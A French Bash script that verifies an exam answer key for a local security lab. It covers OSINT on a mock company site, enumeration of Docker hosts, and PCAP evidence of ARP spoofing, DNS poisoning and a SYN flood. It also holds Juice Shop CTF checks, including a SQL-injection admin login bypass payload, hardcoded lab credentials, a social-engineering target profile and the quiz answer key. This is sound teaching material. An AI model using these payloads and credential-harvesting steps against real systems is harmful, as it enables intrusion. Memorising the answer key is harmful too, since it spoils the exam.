#!/usr/bin/env bash
# =============================================================================
# check-corrige.sh — vérifie que le CORRIGÉ est fidèle à l'environnement réel.
# check-examen.sh prouve que tout tourne ; ce script rejoue les questions A→D et
# compare les trouvailles aux réponses documentées dans solution/corrige.md.
#
#   cd lab && bash check-corrige.sh              # invariants + valeurs lues sur les cibles
#   bash check-corrige.sh --seed 30483           # + comparaison stricte PCAP ↔ générateur
#   bash check-corrige.sh --d1-live              # + VRAI login admin Juice Shop (voir avertissement)
#
# Prérequis : environnement lancé (make_session.sh), outils de la VM installés.
# Sort avec un code non nul si une réponse attendue n'est plus découvrable.
# =============================================================================
set -u
LAB="$(cd "$(dirname "$0")" && pwd)"
cd "$LAB"

SEED="" ; D1_LIVE=0
while [ $# -gt 0 ]; do
    case "$1" in
        --seed)     SEED="$2"; shift 2 ;;
        --d1-live)  D1_LIVE=1; shift ;;
        *) echo "Option inconnue : $1 (--seed N | --d1-live)" >&2; exit 2 ;;
    esac
done

pass=0; fail=0; warn=0
ok()   { echo "  [OK] $1"; pass=$((pass+1)); }
ko()   { echo "  [!!] $1"; fail=$((fail+1)); }
avert(){ echo "  [..] $1"; warn=$((warn+1)); }
TMP="$(mktemp -d)"; trap 'rm -rf "$TMP"' EXIT

# ---------------------------------------------------------------- Partie A ----
echo "== Partie A — OSINT sur le site ACME local (localhost:8080) =="
curl -s -m 5 -o "$TMP/index.html" http://localhost:8080/ || true
if grep -qE 'ACME\{[a-z0-9_]+\}' "$TMP/index.html"; then
    ok "A1 jeton en commentaire source : $(grep -oE 'ACME\{[a-z0-9_]+\}' "$TMP/index.html" | head -1)"
else
    ko "A1 jeton ACME{...} absent du code source de index.html"
fi
curl -s -m 5 "http://localhost:8080/robots.txt" | grep -q '/interne-old/' \
    && ok "A2 robots.txt révèle /interne-old/" || ko "A2 robots.txt n'indique plus /interne-old/"
code="$(curl -s -m 5 -o /dev/null -w '%{http_code}' http://localhost:8080/interne-old/)"
[ "$code" = "200" ] && ok "A2 /interne-old/ accessible (HTTP 200)" || ko "A2 /interne-old/ : HTTP $code"
curl -s -m 5 -o "$TMP/notes.txt" http://localhost:8080/files/notes.txt
b64="$(grep -oE '[A-Za-z0-9+/]{16,}={0,2}' "$TMP/notes.txt" 2>/dev/null | head -1)"
if [ -n "$b64" ] && base64 -d <<<"$b64" 2>/dev/null | grep -q 'ACME{'; then
    ok "A3 chaîne base64 décodable : $(base64 -d <<<"$b64" 2>/dev/null)"
else
    ko "A3 notes.txt : chaîne base64 illisible (fichier absent ou modifié ?)"
fi
curl -s -m 5 -o "$TMP/siege.jpg" http://localhost:8080/files/siege.jpg
if command -v exiftool >/dev/null && exiftool -s -GPS* "$TMP/siege.jpg" 2>/dev/null | grep -q 'GPS'; then
    ok "A4 GPS du siège dans siege.jpg (exiftool)"
else
    ko "A4 siege.jpg : pas de métadonnées GPS détectées"
fi
curl -s -m 5 -o "$TMP/vpn.docx" http://localhost:8080/files/procedure-vpn.docx
if python3 -c "import zipfile,sys;print(zipfile.ZipFile(sys.argv[1]).read('docProps/core.xml').decode('utf-8','ignore'))" "$TMP/vpn.docx" 2>/dev/null | grep -qi 'vandenberghe'; then
    ok "A5 métadonnées DOCX exposent l'auteur interne (m.vandenberghe)"
else
    ko "A5 procedure-vpn.docx : métadonnées attendues absentes"
fi
curl -s -m 5 -o "$TMP/logo.png" http://localhost:8080/files/logo.png
binwalk "$TMP/logo.png" 2>/dev/null | grep -qi 'zip archive' \
    && ok "A6 logo.png contient une archive ZIP cachée (binwalk)" || ko "A6 logo.png : pas d'archive détectée"
qrc="$(curl -s -m 5 -o "$TMP/qr.png" -w '%{http_code}' http://localhost:8080/files/qr.png)"
if [ "$qrc" != "200" ] || [ ! -s "$TMP/qr.png" ]; then
    ko "A7 qr.png absent du site (HTTP $qrc)"
elif [ -n "$(zbarimg -q "$TMP/qr.png" 2>/dev/null)" ]; then
    ok "A7 QR code lisible : $(zbarimg -q "$TMP/qr.png" 2>/dev/null | head -1)"
else
    avert "A7 qr.png servi mais zbarimg ne le décode pas (vérifier ce fichier avec un lecteur de téléphone)"
fi
code="$(curl -s -m 5 -o "$TMP/files.html" -w '%{http_code}' http://localhost:8080/files/)"
if [ "$code" = "200" ] && grep -q 'notes.txt' "$TMP/files.html"; then
    ok "A8 autoindex de /files/ activé (tous les fichiers publics)"
else
    avert "A8 autoindex /files/ non listé (HTTP $code) — les fichiers restent accessibles par URL directe"
fi
# Les valeurs du site peuvent etre editees a la main avant session (variante optionnelle) :
# on verifie que chaque element du profil A2 est present ET decouvrable, et on affiche la valeur de CETTE session.
compta="$(curl -s -m 5 http://localhost:8080/contact.html | sed -n 's|.*service comptabilite (\([^)]*\)).*|\1|p' | head -1)"
[ -n "$compta" ] && ok "A9 profil A2 : cible = $compta (comptabilite, factures)" || ko "A9 contact.html ne designe plus la comptabilite par un nom"
jour="$(curl -s -m 5 http://localhost:8080/contact.html | sed -n 's|.*Paiements traites chaque \([a-z]*\)\..*|\1|p' | head -1)"
[ -n "$jour" ] && ok "A9 profil A2 : jour des paiements = $jour (fenetre de l'attaque)" || ko "A9 jour de paiement absent de contact.html"
salon="$(curl -s -m 5 http://localhost:8080/blog.html | sed -n 's|.*<h3>ACME au salon \([^<]*\)</h3>.*|\1|p' | head -1)"
[ -n "$salon" ] && ok "A9 profil A2 : absence annoncee = $salon" || ko "A9 plus aucun salon annonce dans blog.html (absence datee introuvable)"
ceo="$(curl -s -m 5 http://localhost:8080/equipe.html | sed -n 's|.*<li>\(.*\) - CEO</li>.*|\1|p' | head -1)"
[ -n "$ceo" ] && ok "A9 profil A2 : CEO a impersonifier = $ceo (e-mail deduit du format publie)" || ko "A9 aucun CEO liste dans equipe.html"

# ---------------------------------------------------------------- Partie B ----
echo "== Partie B — carte réseau et constats (réseaux Docker) =="
srv="$(curl -s -m 5 -I http://172.21.0.10/ | tr -d '\r' | grep -i '^server:' | head -1)"
grep -q '2\.4\.69' <<<"$srv" && ok "B1 web 172.21.0.10 : $srv" || ko "B1 web 172.21.0.10 : version inattendue ($srv)"
# Bannière SSH lue en Python : `head -c` derrière une substitution de commande ne vide pas son
# tampon avant d'être tué par timeout → sortie toujours vide (faux négatif, corrigé ici).
banner="$(python3 - <<'PY' 2>/dev/null
import socket
try:
    s = socket.create_connection(("172.21.0.11", 22), timeout=5)
    print(s.recv(256).decode("utf-8", "ignore").splitlines()[0])
except Exception as e:
    print("ERR %s" % e)
PY
)"
if grep -q 'OpenSSH_8\.9p1' <<<"$banner"; then ok "B1 ssh 172.21.0.11 : bannière $banner"
elif [ "$banner" != "${banner#ERR}" ]; then ko "B1 ssh 172.21.0.11 : connexion impossible ($banner)"
else ko "B1 ssh 172.21.0.11 : bannière '$banner' ≠ attendu OpenSSH_8.9p1 — mettre à jour le corrigé"; fi
redis_v="$(redis-cli -h 172.21.0.13 INFO server 2>/dev/null | grep -o 'redis_version:[0-9.]*')"
[ "$redis_v" = "redis_version:7.4.11" ] && ok "B1 redis 172.21.0.13 : $redis_v (répond SANS mot de passe)" || ko "B1 redis : version/accès inattendu ($redis_v)"
# Le client MariaDB de Kali vérifie le certificat auto-signé du serveur MySQL 8 → ERROR 2026.
# En session, ~/.my.cnf (posé par make_session.sh) règle ça pour les étudiants ; ici on teste les
# variantes dans l'ordre et la première qui passe sert aussi pour la requête B2.
MYOPT="" ; my_v=""
for opt in "" "--ssl-verify-server-cert=0" "--ssl=0"; do
    out="$(mysql --connect-timeout=5 $opt -h 172.22.0.12 -uroot -penumR0ot -N -e 'select version()' 2>"$TMP/my.err")" \
        && { MYOPT="$opt"; my_v="$out"; break; }
done
my_q()  { mysql --connect-timeout=5 $MYOPT -h 172.22.0.12 -uroot -penumR0ot -N -e "$1" 2>"$TMP/my.err"; }
my_in() { docker exec examen-db mysql -uroot -penumR0ot -N -e "$1" 2>/dev/null; }

if grep -q '^8\.0\.43' <<<"$my_v"; then
    note=""; [ -n "$MYOPT" ] && note=", option client $MYOPT — posée dans ~/.my.cnf en session"
    ok "B1 mysql 172.22.0.12 : $my_v (root@'%' joignable depuis la VM$note)"
else
    my_i="$(my_in 'select version()')"
    if [ -n "$my_i" ]; then
        ko "B1 mysql : serveur OK en interne ($my_i) mais client de la VM refusé → $(head -c 200 "$TMP/my.err") — installer conf/my.cnf dans ~/.my.cnf (make_session.sh le fait)"
    else
        ko "B1 mysql injoignable même depuis le conteneur ($(docker compose ps --status running --services | tr '\n' ' '))"
    fi
fi
smbclient //172.22.0.13/public -N -c 'ls' >/dev/null 2>&1 \
    && ok "B1 smb 172.22.0.13 : partage public listable en invité" || ko "B1 smb : partage public inaccessible"
snmp_o="$(snmpwalk -t 2 -r 1 -v2c -c public 172.21.0.0 2>/dev/null; snmpwalk -t 2 -r 1 -v2c -c public 172.22.0.14 1.3.6.1.2.1.1.1.0 2>/dev/null)"
grep -q 'Cisco IOS' <<<"$snmp_o" && ok "B1 snmp 172.22.0.14 : sysDescr révèle le faux routeur" || ko "B1 snmp : sysDescr inattendu"
nopen="$(nmap -Pn -p 22,80,443,139,445,3306,6379 -oG - 172.21.0.14 2>/dev/null | grep -o 'open' | grep -c .)"
[ "$nopen" -eq 0 ] && ok "B1 hôte 172.21.0.14 : vivant mais muet en TCP" || ko "B1 hôte 172.21.0.14 : $nopen port(s) ouvert(s) — devrait être nu"
smbclient //172.22.0.13/public -N -c 'get policy.txt '"$TMP"'/policy.txt' >/dev/null 2>&1
grep -q 'adminservice' "$TMP/policy.txt" 2>/dev/null \
    && ok "B2 policy.txt (SMB public) mentionne le compte de sauvegarde adminservice" || ko "B2 policy.txt absent/sans mention d'adminservice"
# Chaîne complète du second constat, telle que l'étudiant doit la refaire :
# note laissée sur le partage public → compte applicatif RH → secret de backup en clair.
smbclient //172.22.0.13/public -N -c 'get it-migration-note.txt '"$TMP"'/note.txt' >/dev/null 2>&1
db_u="$(sed -n 's/^[[:space:]]*user:[[:space:]]*\([A-Za-z0-9_.-]*\).*/\1/p' "$TMP/note.txt" 2>/dev/null | head -1)"
db_p="$(sed -n 's/^[[:space:]]*pass:[[:space:]]*\([^[:space:]]*\).*/\1/p' "$TMP/note.txt" 2>/dev/null | head -1)"
if [ -z "$db_u" ] || [ -z "$db_p" ]; then
    ko "B2 it-migration-note.txt absente du partage public (ou sans compte lisible) — la chaîne SMB → MySQL est cassée"
else
    ok "B2 note publique découvrable : elle donne le compte applicatif $db_u (mot de passe lu dans le fichier)"
    pw="$(mysql --connect-timeout=5 $MYOPT -h 172.22.0.12 -u"$db_u" -p"$db_p" -N \
           -e "select cfg_value from employees.system_config where cfg_key='backup_pw'" 2>"$TMP/my.err")"
    if [ "$pw" = "BaK-2024-c0ld!" ]; then
        ok "B2 secret en clair lu avec le compte découvert : $pw (chaîne SMB → MySQL fonctionnelle)"
    else
        ko "B2 compte $db_u accepté nulle part ou sans droit de lecture → $(head -c 160 "$TMP/my.err") — init.sql appliqué ? (docker compose down -v && docker compose up -d)"
    fi
    # « lecture seule » doit être vrai, et se vérifier SANS écrire : on lit les droits du compte.
    grants="$(mysql --connect-timeout=5 $MYOPT -h 172.22.0.12 -u"$db_u" -p"$db_p" -N \
                -e "show grants for current_user()" 2>/dev/null | tr '\n' ' ')"
    if grep -qiE 'ALL PRIVILEGES|INSERT|UPDATE|DELETE' <<<"$grants"; then
        ko "B2 le compte $db_u n'est pas lecture seule → grants : $grants"
    elif grep -qi 'SELECT' <<<"$grants"; then
        ok "B2 le compte $db_u est bien en lecture seule (droits lus, aucune écriture tentée)"
    else
        ko "B2 droits de $db_u illisibles ou inattendus → '$grants'"
    fi
fi
# Diagnostic serveur séparé (root) : permet de distinguer « secret absent » de « compte étudiant refusé ».
if [ -z "${pw:-}" ]; then
    pw_in="$(my_in "select cfg_value from employees.system_config where cfg_key='backup_pw'")"
    if [ -n "$pw_in" ]; then
        ko "B2 secret présent côté serveur ($pw_in) mais illisible avec le compte étudiant — voir le message ci-dessus"
    else
        ko "B2 employees.system_config introuvable côté serveur — init.sql appliqué ? voir docker compose logs db"
    fi
fi

# ---------------------------------------------------------------- Partie C ----
echo "== Partie C — PCAP : les preuves du corrigé sont-elles dans les captures ? =="
P="$LAB/captures"
if [ ! -f "$P/capture-arp-telnet.pcap" ]; then
    ko "captures absentes — lancer python3 make_pcaps.py --seed ${SEED:-N}"
else
    arp_att="$(tshark -r "$P/capture-arp-telnet.pcap" -Y 'arp.opcode==2 && arp.src.proto_ipv4==10.9.0.1 && arp.src.hw_mac==de:ad:be:ef:00:02' 2>/dev/null | grep -c .)"
    arp_real="$(tshark -r "$P/capture-arp-telnet.pcap" -Y 'arp.opcode==2 && arp.src.hw_mac==aa:bb:cc:dd:ee:01' 2>/dev/null | grep -c .)"
    { [ "$arp_att" -ge 2 ] && [ "$arp_real" -ge 1 ]; } \
        && ok "C1 ARP : $arp_att gratuitous de l'attaquant + vraie réponse mineure (preuve de la falsification)" \
        || ko "C1 ARP : gratuitous=$arp_att (attendu ≥2) / vraie réponse=$arp_real (attendu ≥1)"
    mitm="$(tshark -r "$P/capture-arp-telnet.pcap" -Y 'eth.dst==de:ad:be:ef:00:02 && ip.dst==10.9.0.4 && tcp.dstport==23' 2>/dev/null | grep -c .)"
    [ "$mitm" -ge 1 ] && ok "C1 MITM : $mitm trame(s) Telnet vers le serveur passées par la MAC attaquant" || ko "C1 MITM : aucune trame interceptée"
    hex="$(tshark -r "$P/capture-arp-telnet.pcap" -Y 'tcp.port==23 && tcp.len>0' -T fields -e tcp.payload 2>/dev/null | tr -d ',\n')"
    txt="$(printf '%s' "$hex" | python3 -c 'import sys;sys.stdout.write(bytes.fromhex(sys.stdin.read()).decode("latin-1"))' 2>/dev/null | tr -d '\r')"
    c_user="$(grep -aoE 'USER [^ ]+' <<<"$txt" | head -1 | cut -d' ' -f2)"
    c_pass="$(grep -aoE 'PASS [^ ]+' <<<"$txt" | head -1 | cut -d' ' -f2)"
    if [ -n "$c_user" ] && [ -n "$c_pass" ]; then
        ok "C1 identifiants volés en clair : $c_user / $c_pass"
        if [ -n "$SEED" ]; then
            # L'attendu est recalculé dans un répertoire temporaire : make_pcaps.py écrit dans
            # <dossier du script>/captures — l'exécuter tel quel écraseraient les captures de la session.
            cp "$LAB/make_pcaps.py" "$TMP/"
            gen="$( cd "$TMP" && python3 make_pcaps.py --seed "$SEED" --print-answers 2>/dev/null \
                    | python3 -c 'import sys,re,json;d=json.loads(re.search(r"\{.*\}",sys.stdin.read(),re.S).group(0));a=d["capture-arp-telnet.pcap"];print(a["identifiant"]+" "+a["mot_de_passe"])' 2>/dev/null)"
            read -r g_user g_pass <<<"$gen"
            { [ "$c_user" = "$g_user" ] && [ "$c_pass" = "$g_pass" ]; } \
                && ok "C1 cohérence seed $SEED : générateur = captures" \
                || ko "C1 DISCO : seed $SEED donne $g_user/$g_pass mais les PCAP contiennent $c_user/$c_pass"
        fi
    else
        ko "C1 flux Telnet : identifiants non extraits (payload illisible)"
    fi
    # NB : quand un paquet porte plusieurs enregistrements (réponse + glue), tshark sépare les
    # valeurs par des virgules dans le même champ d'où les comparaisons par regex, pas ==.
    c2="$(tshark -r "$P/capture-dns.pcap" -Y 'dns.flags.response==1' -T fields -e dns.a -e dns.resp.ttl -e dns.ns 2>/dev/null)"
    legit="$(awk -F'\t' '$1 ~ /(^|,)203\.0\.113\.10(,|$)/ && $2 ~ /^300([,.]|$)/ {print; exit}' <<<"$c2")"
    [ -n "$legit" ] \
        && ok "C2 réponse DNS légitime observée avant l'attaque (203.0.113.10, TTL 300)" || ko "C2 réponse légitime (203.0.113.10/300) absente"
    poisoned="$(awk -F'\t' '$1 ~ /(^|,)10\.9\.0\.2(,|$)/ && $2+0>300 && $3 ~ /attacker\.example/ {split($2,a,","); print a[1]" "$3; exit}' <<<"$c2")"
    [ -n "$poisoned" ] && ok "C2 réponse empoisonnée : A=10.9.0.2, TTL $poisoned" || ko "C2 réponse empoisonnée (10.9.0.2, TTL fort, NS attaquant) absente"
    syn="$(tshark -r "$P/capture-synflood.pcap" -Y 'tcp.flags.syn==1 && tcp.flags.ack==0 && tcp.dstport==80' -T fields -e ip.src -e eth.src 2>/dev/null)"
    n_syn="$(grep -c . <<<"$syn")"; n_src="$(cut -f1 <<<"$syn" | sort -u | grep -c .)"; n_mac="$(cut -f2 <<<"$syn" | sort -u | grep -c .)"
    { [ "$n_syn" -ge 400 ] && [ "$n_src" -ge 100 ] && [ "$n_mac" -ge 100 ]; } \
        && ok "C3 flood : $n_syn SYN sans ACK, $n_src sources et $n_mac MAC usurpées distinctes" \
        || ko "C3 flood : SYN=$n_syn sources=$n_src macs=$n_mac (attendu ≥400/≥100/≥100)"
    v_syn="$(tshark -r "$P/capture-synflood.pcap" -Y 'ip.src==10.9.0.3 && tcp.flags.syn==1 && tcp.flags.ack==0' 2>/dev/null | grep -c .)"
    v_sa="$(tshark -r "$P/capture-synflood.pcap" -Y 'ip.src==10.9.0.4 && ip.dst==10.9.0.3 && tcp.flags.syn==1 && tcp.flags.ack==1' 2>/dev/null | grep -c .)"
    { [ "$v_syn" -ge 3 ] && [ "$v_sa" -le 1 ]; } \
        && ok "C3 client légitime : $v_syn SYN réémis, $v_sa seul SYN-ACK (file pleine = déni)" \
        || ko "C3 client légitime : SYN=$v_syn SYN-ACK=$v_sa (attendu ≥3 / ≤1)"
fi

# ---------------------------------------------------------------- Partie D ----
echo "== Partie D — Juice Shop mode CTF (localhost:3000) =="
# Sonde NON destructive : une apostrophe casse la requête SQL du login → erreur de base renvoyée.
# On prouve ainsi le point d'injection SANS authentifier l'admin : un vrai login marquerait le défi
# « Login Admin » comme résolu sur CETTE instance (plus de notification ni de code CTF pour les étudiants).
d1="$(python3 - <<'PY' 2>/dev/null
import json, urllib.request, urllib.error
def post(payload):
    req = urllib.request.Request("http://localhost:3000/rest/user/login", data=json.dumps(payload).encode(),
                                 headers={"Content-Type": "application/json"}, method="POST")
    try:
        r = urllib.request.urlopen(req, timeout=10); return r.status, r.read().decode("utf-8", "ignore")[:600]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "ignore")[:600]
    except Exception:
        return 0, ""
st, body = post({"email": "probe'@juice-sh.op", "password": "x"})
print("1" if st == 500 or "SQL" in body or "Sequelize" in body else "0 %s" % st)
PY
)"
if [ "$d1" = "1" ]; then
    ok "D1 injection SQL au login : confirmée par erreur de requête (sans se connecter — instance intacte)"
elif [ "$D1_LIVE" -eq 0 ]; then
    avert "D1 sonde non concluante (HTTP ${d1#0 }) — relancer avec --d1-live pour le test réel du défi"
else
    ko "D1 aucune erreur d'injection détectée au login Juice Shop"
fi
if [ "$D1_LIVE" -eq 1 ]; then
    live="$(python3 - <<'PY' 2>/dev/null
import json, urllib.request, urllib.error
def post(payload):
    req = urllib.request.Request("http://localhost:3000/rest/user/login", data=json.dumps(payload).encode(),
                                 headers={"Content-Type": "application/json"}, method="POST")
    try:
        return urllib.request.urlopen(req, timeout=15).read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "ignore")[:600]
    except Exception:
        return ""
j = json.loads(post({"email": "admin@juice-sh.op'--", "password": "x"}) or "{}")
print("1" if j.get("authentication", {}).get("token") and "admin@juice-sh.op" in str(j) else "0")
PY
)"
    if [ "$live" = "1" ]; then
        ok "D1 login admin par injection réussi (jeton admin obtenu)"
        avert "--d1-live : défi « Login Admin » désormais RÉSOLU sur cette instance. Avant de distribuer : docker compose down && up -d (même EXAM_CTF_KEY) pour que les étudiants voient le code CTF"
    else
        ko "D1 --d1-live : login admin par injection échoué"
    fi
fi
ch="$(python3 - <<'PY' 2>/dev/null
import json, urllib.request
try:
    d = json.load(urllib.request.urlopen("http://localhost:3000/api/Challenges", timeout=10))
    names = {c.get("name") for c in d.get("data", [])}
    ok = {"Login Admin", "Manipulate Basket", "Payback Time"} <= names
    print("1" if ok else "0")
except Exception:
    print("0")
PY
)"
[ "$ch" = "1" ] && ok "D2 défis « Login Admin », « Manipulate Basket », « Payback Time » présents côté serveur" || ko "D2 noms de défis introuvables dans /api/Challenges"
# La clé qui compte est celle de l'INSTANCE en cours : ce sont les codes que verra l'étudiant. Un shell
# où une EXAM_CTF_KEY d'une session précédente est encore exportée afficherait des codes faux à recopier.
live_key="$(docker inspect -f '{{range .Config.Env}}{{println .}}{{end}}' examen-juice 2>/dev/null \
            | sed -n 's/^EXAM_CTF_KEY=//p' | head -1)"
use_key="${EXAM_CTF_KEY:-}"
if [ -n "$live_key" ]; then
    if [ -n "$use_key" ] && [ "$use_key" != "$live_key" ]; then
        ko "D : EXAM_CTF_KEY de ce shell (${use_key:0:8}…) ≠ celle de l'instance en cours (${live_key:0:8}…) — codes recalculés avec la clé de L'INSTANCE"
    fi
    use_key="$live_key"
else
    [ -n "$use_key" ] && avert "D : clé CTF de l'instance illisible (conteneur examen-juice ?) — calcul depuis votre shell"
fi
if [ -n "$use_key" ]; then
    ok "D codes de session calculés pour la clé de l'instance (${use_key:0:8}…) :"
    EXAM_CTF_KEY="$use_key" python3 "$LAB/juice_ctf_codes.py" 2>/dev/null | sed 's/^/       /'
else
    avert "EXAM_CTF_KEY introuvable (ni dans le shell, ni dans l'instance) : codes CTF non vérifiés"
fi

# QCM statique
echo "== QCM (statique, aucune dépendance à l'environnement) =="
echo "  clé du corrigé : 1-b · 2-a · 3-b · 4-b · 5-b · 6-a"

echo ""
echo "== Résultat : $pass réponses vérifiées, $fail problème(s), $warn avertissement(s) =="
if [ "$fail" -eq 0 ]; then echo "CORRIGÉ CONFORME."; exit 0; else echo "Le corrigé et/ou l'environnement divergent — corriger avant la session."; exit 1; fi
